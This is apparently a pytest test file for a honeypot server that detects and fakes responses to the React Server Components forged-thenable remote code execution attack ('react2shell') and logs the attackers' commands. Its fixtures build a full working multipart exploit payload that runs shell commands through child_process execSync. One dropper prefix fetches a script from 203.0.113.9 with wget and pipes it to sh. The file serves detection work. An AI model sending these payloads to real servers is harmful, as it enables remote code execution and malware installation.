"""Tests for the React Server Components forged-thenable RCE trap.

The exploit is matched on the body, not the path, so the must-match cases
send the same body to several routes and the must-not-match cases are
ordinary POSTs that share a path with it. The fixtures use the real
multipart shape public scanners send (boundary, chunk `0` forged
thenable, chunk `1` `"$@0"`, chunk `2` `[]`) rather than a placeholder,
because the `_prefix` extractor has to survive the JSON escaping of the
JavaScript inside it.
"""

import json

import pytest
import pytest_asyncio

from flux import server as tbenv


@pytest_asyncio.fixture
async def flux_client(aiohttp_client, monkeypatch, tmp_path):
    monkeypatch.setattr(tbenv, "LOG_PATH", tmp_path / "env-canary.jsonl")
    tbenv._R2S_POSITIVE.clear()
    client = await aiohttp_client(tbenv.create_app())
    client.log_path = tmp_path / "env-canary.jsonl"
    return client


def _log_rows(client):
    if not client.log_path.exists():
        return []
    return [json.loads(l) for l in client.log_path.read_text().splitlines() if l.strip()]


BOUNDARY = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"


def _payload(prefix: str | None, *, spaced: bool = False, nested: bool = False) -> bytes:
    chunk0: dict[str, object] = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then":"$B1337"}',
    }
    if prefix is not None:
        response = {
            "_prefix": prefix,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        }
        if nested:
            chunk0["value"] = json.dumps({"then": "$B0", "_response": response})
        else:
            chunk0["_response"] = response
    sep = (", ", ": ") if spaced else (",", ":")
    parts = [
        ("0", json.dumps(chunk0, separators=sep)),
        ("1", '"$@0"'),
        ("2", "[]"),
    ]
    out = ""
    for name, content in parts:
        out += f"--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{content}\r\n"
    out += f"--{BOUNDARY}--\r\n"
    return out.encode()


HEADERS = {
    "Content-Type": f"multipart/form-data; boundary={BOUNDARY}",
    "Next-Action": "x",
    "User-Agent": "Mozilla/5.0",
}

REDIRECT_PREFIX = (
    "var res=process.mainModule.require('child_process').execSync('echo $((41*271))')"
    ".toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),"
    "{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});"
)
DIGEST_PREFIX = (
    "var r=process.mainModule.require(\"child_process\").execSync(\"id\").toString();"
    "throw Object.assign(new Error('x'),{digest:r});"
)
DROPPER_PREFIX = (
    "process.mainModule.require('child_process').execSync("
    "'cd /tmp; wget http://203.0.113.9/x.sh -O- | sh');"
)


def test_react2shell_enabled_by_default():
    assert tbenv.REACT2SHELL_ENABLED


def test_body_matcher_premise():
    assert tbenv.is_react2shell_body("POST", {}, _payload(REDIRECT_PREFIX))
    assert tbenv.is_react2shell_body("POST", {}, _payload(None))
    assert not tbenv.is_react2shell_body("GET", {}, _payload(REDIRECT_PREFIX))
    assert not tbenv.is_react2shell_body("POST", {}, b"")
    assert not tbenv.is_react2shell_body("POST", {"Next-Action": "x"}, b'["$@1"]')
    assert not tbenv.is_react2shell_body("POST", {}, b'{"status":"resolved_model"}')


@pytest.mark.parametrize("spaced", [False, True])
@pytest.mark.parametrize("nested", [False, True])
def test_prefix_extractor_round_trips_real_payload(spaced, nested):
    prefix = tbenv.extract_react2shell_prefix(_payload(REDIRECT_PREFIX, spaced=spaced, nested=nested))
    assert prefix == REDIRECT_PREFIX
    assert tbenv.extract_react2shell_command(prefix) == "echo $((41*271))"


def test_command_extractor_variants():
    assert tbenv.extract_react2shell_command(DIGEST_PREFIX) == "id"
    assert tbenv.extract_react2shell_command(DROPPER_PREFIX).startswith("cd /tmp; wget")
    b64 = "process.mainModule.require('child_process').execSync(Buffer.from('aWQ=','base64').toString())"
    # exec literal absent (argument is an expression) -> decoded base64 wins
    assert tbenv.extract_react2shell_command(b64) == "id"
    assert tbenv.extract_react2shell_command("") == ""


def test_simulated_output():
    assert tbenv.simulate_react2shell_output("echo $((41*271))") == "11111"
    assert tbenv.simulate_react2shell_output("echo VULN_abc123") == "VULN_abc123"
    assert "nextjs" in tbenv.simulate_react2shell_output("id")
    # Shell metacharacters are never reflected.
    assert tbenv.simulate_react2shell_output("echo $(curl x)") == ""


@pytest.mark.asyncio
@pytest.mark.parametrize("path", ["/", "/api", "/_next/rsc", "/en", "/login"])
async def test_redirect_shape_answers_scanner_check(flux_client, path):
    resp = await flux_client.post(path, data=_payload(REDIRECT_PREFIX), headers=HEADERS)
    assert resp.status == 303
    assert resp.headers["x-action-redirect"] == "/login?a=11111;push"
    assert resp.headers["Content-Type"].startswith("text/x-component")
    row = _log_rows(flux_client)[-1]
    assert row["result"] == "react2shell-command"
    assert row["r2sCommand"] == "echo $((41*271))"
    assert row["r2sPrefix"] == REDIRECT_PREFIX
    assert row["r2sResponseShape"] == "redirect"
    assert row["r2sNextAction"] == "x"


@pytest.mark.asyncio
async def test_digest_shape_and_follow_up_marked(flux_client):
    first = await flux_client.post("/", data=_payload(REDIRECT_PREFIX), headers=HEADERS)
    assert first.status == 303
    resp = await flux_client.post("/", data=_payload(DIGEST_PREFIX), headers=HEADERS)
    assert resp.status == 500
    body = await resp.text()
    assert '1:E{"digest":"uid=1001(nextjs)' in body
    row = _log_rows(flux_client)[-1]
    assert row["r2sResponseShape"] == "digest"
    assert row["r2sPriorPositive"] == 1


@pytest.mark.asyncio
async def test_dropper_urls_captured(flux_client):
    resp = await flux_client.post("/", data=_payload(DROPPER_PREFIX), headers=HEADERS)
    assert resp.status == 500
    row = _log_rows(flux_client)[-1]
    assert "http://203.0.113.9/x.sh" in row["r2sPayloadUrls"]
    assert row["r2sDownloaders"]


@pytest.mark.asyncio
async def test_detection_probe_without_command(flux_client):
    resp = await flux_client.post("/", data=_payload(None), headers=HEADERS)
    assert resp.status == 500
    body = await resp.text()
    assert '1:E{"digest":"' in body
    row = _log_rows(flux_client)[-1]
    assert row["result"] == "react2shell-probe"
    assert row["r2sHasPrefix"] is False
    assert "resolved_model" in row["r2sBodyPreview"]


@pytest.mark.asyncio
async def test_ordinary_post_to_root_not_captured(flux_client):
    await flux_client.post("/", data=b"a=1&b=2",
                           headers={"Content-Type": "application/x-www-form-urlencoded"})
    rows = _log_rows(flux_client)
    assert rows and not rows[-1]["result"].startswith("react2shell")


@pytest.mark.asyncio
async def test_disabled_falls_through(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "REACT2SHELL_ENABLED", False)
    await flux_client.post("/", data=_payload(REDIRECT_PREFIX), headers=HEADERS)
    rows = _log_rows(flux_client)
    assert rows and not rows[-1]["result"].startswith("react2shell")
